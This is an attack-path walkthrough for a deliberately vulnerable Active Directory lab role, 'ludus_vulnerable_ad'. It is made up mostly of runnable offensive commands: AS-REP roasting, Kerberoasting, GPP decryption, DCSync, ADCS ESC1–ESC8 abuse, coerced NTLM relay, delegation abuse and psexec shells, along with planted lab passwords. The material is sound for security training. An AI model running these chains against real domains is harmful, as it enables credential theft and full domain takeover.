# Intended attack paths — `ludus_vulnerable_ad`

A walkthrough of the chains this role is built to teach, in roughly the order you
would hit them on a black-box engagement: **anonymous recon → first credential →
domain foothold → Domain Admin**, plus the ADCS and relay/coercion side-quests.

> Lab only. Everything below assumes the isolated Ludus range this role deployed,
> that you own it, and that you are authorized to attack it.

## Lab facts (defaults)

| Thing | Value |
|---|---|
| Domain | `spidersweb.local` (NetBIOS `SPIDERSWEB`) |
| DC / CA | `DC01` — `10.X.10.10` |
| Member server | `SRV02` `10.X.10.11` (relay target + unconstrained delegation) |
| Attacker (Kali) | `10.X.10.99` |
| DCSync ACL holder | `lolth` |
| ESC7 principal | `lolth` (`ManageCA` + `ManageCertificates`) |
| GPP cpassword acct | `anansi` / `Local*8` |
| Constrained-deleg acct | `svc_mordred` / `Winter2024!` → `CIFS/DC01` (protocol transition) |
| RBCD writable target | `arasta` holds `GenericWrite` over `SRV02$` |
| Vuln cert templates | `VulnESC1` `VulnESC2` `VulnESC3` `VulnESC4` |

Set some shell vars on Kali first:

```bash
export DC=10.X.10.10 DOMAIN=spidersweb.local DCHOST=DC01.spidersweb.local
echo "$DC $DCHOST DC01 spidersweb.local" | sudo tee -a /etc/hosts   # Kerberos needs names
```

---

## 0. Anonymous recon (no credentials)

**SMB null session** — enumerate users, shares, policy:

```bash
nxc smb $DC -u '' -p '' --users --shares --pass-pol
# RID brute works too if --users is thin:
nxc smb $DC -u '' -p '' --rid-brute 5000
```

**LDAP null session / anonymous bind** — pull the directory unauthenticated:

```bash
ldapsearch -x -H ldap://$DC -b "dc=spidersweb,dc=local" "(objectClass=user)" sAMAccountName description
# windapsearch alternative:
windapsearch -d $DOMAIN --dc-ip $DC -U --full
```

Two freebies fall straight out of this:

- **Passwords in `description`** — `ldapsearch` above shows them in the clear:
  `arasta` → `Backup#Admin2024`, `ishkanah` → `Sql$erver2022`.
- A full user list to feed AS-REP roasting.

---

## 1. AS-REP roast (still no credentials)

Any account with pre-auth disabled (`svc_quelaag`, `lolth`) coughs up a
crackable hash without authentication:

```bash
impacket-GetNPUsers $DOMAIN/ -usersfile users.txt -dc-ip $DC -format hashcat -outputfile asrep.txt
# or, from the null-session user list:
nxc ldap $DC -u '' -p '' --asreproast asrep.txt
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

`lolth` (`Spring2024!`) and `svc_quelaag` (`Autumn2023!`) crack in seconds —
and `lolth` is the account that matters (see step 4).

---

## 2. Kerberoast (needs any one credential)

Use any cracked/leaked cred from above (e.g. `arasta`) to roast every SPN:

```bash
impacket-GetUserSPNs $DOMAIN/arasta:'Backup#Admin2024' -dc-ip $DC -request -outputfile tgs.txt
# or
nxc ldap $DC -u arasta -p 'Backup#Admin2024' --kerberoasting tgs.txt
hashcat -m 13100 tgs.txt /usr/share/wordlists/rockyou.txt
```

`svc_shelob` / `svc_aragog` / `svc_ungoliant` all crack (`Summer2023!`, `Password1!`,
`Welcome2024!`).

---

## 3. GPP cpassword (SMB → SYSVOL)

The planted `Groups.xml` in SYSVOL is readable by any domain user and decrypts
with the public MS14-025 key:

```bash
nxc smb $DC -u arasta -p 'Backup#Admin2024' -M gpp_password
# or manually:
impacket-Get-GPPPassword 'spidersweb.local/arasta:Backup#Admin2024'@$DC
```

→ `anansi` / `Local*8`.

---

## 4. Domain foothold → Domain Admin via DCSync

`lolth` (cracked in step 1) was granted **Replicating Directory Changes**
rights by the role. That is game over — replicate the KRBTGT and Administrator
hashes straight off the DC:

```bash
impacket-secretsdump 'spidersweb.local/lolth:Spring2024!'@$DC -just-dc
# target just the good stuff:
impacket-secretsdump 'spidersweb.local/lolth:Spring2024!'@$DC -just-dc-user krbtgt
impacket-secretsdump 'spidersweb.local/lolth:Spring2024!'@$DC -just-dc-user Administrator
```

Pass-the-hash as Administrator, or forge a golden ticket with the KRBTGT hash.
Confirm the path first with BloodHound:

```bash
bloodhound-python -d $DOMAIN -u lolth -p 'Spring2024!' -ns $DC -c All --zip
# look for the "DCSync" / "GetChangesAll" edge from lolth to the domain
```

---

## 5. ADCS — the certificate paths

Enumerate first; `certipy` labels each finding by its ESC class:

```bash
certipy find -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC -vulnerable -stdout
```

### ESC1 — enrollee-supplies-subject + client auth (`VulnESC1`)

Request a cert for a privileged user by supplying their UPN as the SAN, then
authenticate as them:

```bash
certipy req -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC \
  -ca vuln-lab-CA -template VulnESC1 -upn administrator@spidersweb.local
certipy auth -pfx administrator.pfx -dc-ip $DC   # -> NT hash / TGT for Administrator
```

### ESC2 / ESC3 (`VulnESC2`, `VulnESC3`)

- **ESC2** (`VulnESC2`, Any Purpose EKU): the issued cert is valid for *any*
  purpose, including client auth — request it and use it the same way as ESC1.
- **ESC3** (`VulnESC3`, Certificate Request Agent EKU): enroll an *enrollment
  agent* cert, then request a cert **on behalf of** a privileged user:

```bash
certipy req -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC -ca vuln-lab-CA -template VulnESC3
certipy req -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC -ca vuln-lab-CA \
  -template User -on-behalf-of 'SPIDERSWEB\administrator' -pfx arasta.pfx
```

### ESC4 — writable template (`VulnESC4`)

`Domain Users` hold `GenericAll` on the template object, so reconfigure it into
an ESC1 and then exploit it:

```bash
certipy template -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC -template VulnESC4 -write-default-configuration
# now VulnESC4 behaves like ESC1 -> request with -upn administrator@spidersweb.local as above
```

### ESC6 — SAN injection on *any* template

Because `EDITF_ATTRIBUTESUBJECTALTNAME2` is set CA-wide, even the stock `User`
template honors a requested SAN:

```bash
certipy req -u arasta@spidersweb.local -p 'Backup#Admin2024' -dc-ip $DC \
  -ca vuln-lab-CA -template User -upn administrator@spidersweb.local
```

### ESC7 — CA management rights (`lolth`)

`lolth` holds `ManageCA` + `ManageCertificates`. Classic path: flip on the
ESC6 flag yourself (or approve a pending request):

```bash
certipy ca -u lolth@spidersweb.local -p 'Spring2024!' -dc-ip $DC -ca vuln-lab-CA \
  -enable-template SubCA        # or toggle EDITF flag, then request as in ESC6
```

### ESC8 — NTLM relay to Web Enrollment

Combine with coercion (step 6): coerce `DC01$` to authenticate to you, relay it to
the CA's HTTP enrollment endpoint, get a DC certificate, then DCSync:

```bash
certipy relay -target http://$DC/certsrv/certfnsh.asp -template DomainController &
# then coerce DC01$ (PetitPotam / PrinterBug) at your relay listener
certipy auth -pfx dc01.pfx -dc-ip $DC   # -> DC$ hash -> DCSync
```

---

## 6. Relay & coercion (SMB signing off, Spooler on, unconstrained SRV02)

The member server has **SMB signing disabled** and the DC has **LDAP signing /
channel binding** relaxed, so coerced authentication can be relayed.

**Coerce** the DC to authenticate to you:

```bash
PetitPotam.py -u arasta -p 'Backup#Admin2024' 10.X.10.99 $DC    # MS-EFSR
# or printerbug:
printerbug.py spidersweb.local/arasta:'Backup#Admin2024'@$DC 10.X.10.99 # MS-RPRN (Spooler)
```

**Relay** it. Two good targets in this lab:

```bash
# LDAP relay to the DC (signing relaxed) -> grant yourself DCSync / RBCD:
impacket-ntlmrelayx -t ldap://$DC --escalate-user arasta --no-dump
# SMB relay to a member server with signing off:
impacket-ntlmrelayx -t smb://10.X.10.11 -smb2support -socks
```

**Unconstrained delegation (SRV02):** if you land admin on `SRV02`, coerce
`DC01$` to authenticate *to* SRV02, capture its TGT from memory, and replay it:

```bash
# on SRV02 (as local admin):
Rubeus.exe monitor /interval:5 /nowrap
# from Kali, coerce DC01$ -> SRV02, then extract the DC TGT and DCSync with it
```

---

## 7. Constrained delegation (KCD + protocol transition)

The role creates `svc_mordred` with an SPN (`HTTP/app01.spidersweb.local`), an
allowed-to-delegate-to list (`CIFS/DC01.spidersweb.local`), and the
`TRUSTED_TO_AUTH_FOR_DELEGATION` flag set — "constrained delegation, use any
authentication protocol". That flag is the whole point: the account can call
**S4U2Self** to mint a forwardable ticket *to itself* as any user, then
**S4U2Proxy** to the allowed SPN — no inbound ticket required.

Because it carries an SPN, `svc_mordred` is also **kerberoastable**, so you
don't even need to be handed its password:

```bash
# roast it with any domain cred, then crack:
nxc ldap $DC -u arasta -p 'Backup#Admin2024' --kerberoasting tgs.txt
hashcat -m 13100 tgs.txt /usr/share/wordlists/rockyou.txt   # -> Winter2024!
```

Find it with BloodHound (the `AllowedToDelegate` edge from `svc_mordred` to
`DC01`), then abuse it to impersonate a Domain Admin to the DC's file service:

```bash
# impersonate Administrator to CIFS on the DC:
impacket-getST -spn 'CIFS/DC01.spidersweb.local' \
    -impersonate Administrator 'spidersweb.local/svc_mordred:Winter2024!'
export KRB5CCNAME=Administrator@CIFS_DC01.spidersweb.local@SPIDERSWEB.LOCAL.ccache
# now use the ticket - e.g. DCSync or a shell on the DC:
impacket-secretsdump -k -no-pass DC01.spidersweb.local -just-dc
impacket-psexec   -k -no-pass DC01.spidersweb.local
```

> Prefer the harder, "Kerberos only" variant? Set `protocol_transition: false`
> in the account's vars — then you must first capture an inbound forwardable
> TGS to `svc_mordred` before S4U2Proxy will work.

---

## 8. Resource-Based Constrained Delegation (RBCD)

Here the vuln is a **writable computer object**, not a pre-wired trust: the role
grants `arasta` **`GenericWrite`** over `SRV02$`. Anyone who can write a computer
object can set its `msDS-AllowedToActOnBehalfOfOtherIdentity` and take it over.
BloodHound shows this as a `GenericWrite` edge from `arasta` to `SRV02`.

You need an account *with an SPN* to delegate **from**. The default
`MachineAccountQuota = 10` lets any domain user add one:

```bash
# 1) add a computer account you control:
impacket-addcomputer -computer-name 'EVIL$' -computer-pass 'EvilPass123!' \
    -dc-ip $DC 'spidersweb.local/arasta:Backup#Admin2024'

# 2) point SRV02's RBCD at it (uses your GenericWrite over SRV02$):
impacket-rbcd -delegate-from 'EVIL$' -delegate-to 'SRV02$' -action write \
    -dc-ip $DC 'spidersweb.local/arasta:Backup#Admin2024'

# 3) S4U as Administrator to SRV02, then PsExec / secretsdump:
impacket-getST -spn 'cifs/SRV02.spidersweb.local' -impersonate Administrator \
    -dc-ip $DC 'spidersweb.local/EVIL$:EvilPass123!'
export KRB5CCNAME=Administrator@cifs_SRV02.spidersweb.local@SPIDERSWEB.LOCAL.ccache
impacket-psexec -k -no-pass SRV02.spidersweb.local
```

> No MachineAccountQuota? If it's been set to 0, delegate from any account you
> already control that has an SPN (e.g. `svc_mordred`) instead of adding `EVIL$`.
> Change the writable principal/target or `GenericWrite`→`GenericAll` in
> `vuln_ad_rbcd_writable_targets`.

---

## TL;DR shortest path to DA

1. `nxc smb $DC -u '' -p '' --users` → user list (null session)
2. `GetNPUsers` → crack **lolth** (AS-REP, pre-auth off)
3. `secretsdump …lolth… -just-dc` → **DCSync** (that account has replication rights)

Three steps, no admin creds required — everything else (Kerberoast, GPP, the ADCS
zoo, relay/coercion) is there so you can practice each primitive in isolation.
